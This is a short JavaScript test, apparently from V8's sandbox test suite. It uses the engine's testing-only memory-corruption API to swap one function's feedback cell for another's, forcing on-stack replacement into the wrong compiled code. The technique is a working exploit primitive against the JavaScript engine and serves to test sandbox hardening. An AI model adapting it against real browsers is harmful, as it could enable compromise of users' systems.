const kJSFunctionType = Sandbox.getInstanceTypeIdFor('JS_FUNCTION_TYPE');
const kFeedbackCellOffset =
    Sandbox.getFieldOffset(kJSFunctionType, 'feedback_cell');
const memory = new DataView(new Sandbox.MemoryView(0, 0x100000000));

function osr_target(n) {
  let s = 0;
  for (let i = 0; i < n; i++) {
    if (i === 50) __native_OptimizeOsr();
    s += i;
  }
  return s;
}

function victim(n) {
  let s = 0;
  for (let i = 0; i < n; i++) {
    if (i === 50) __native_OptimizeOsr();
    s += i;
  }
  return s + 1;
}

__native_PrepareFunctionForOptimization(osr_target);
__native_PrepareFunctionForOptimization(victim);
osr_target(1);
victim(1);

// Compile OSR code for osr_target into osr_target's FeedbackVector.
osr_target(60);

// Swap victim's feedback_cell to osr_target's feedback_cell and re-enter the
// loop so victim attempts to OSR into osr_target's compiled Code.
const osr_target_cell = memory.getUint32(
    Sandbox.getAddressOf(osr_target) + kFeedbackCellOffset, true);
memory.setUint32(
    Sandbox.getAddressOf(victim) + kFeedbackCellOffset, osr_target_cell, true);

victim(100);
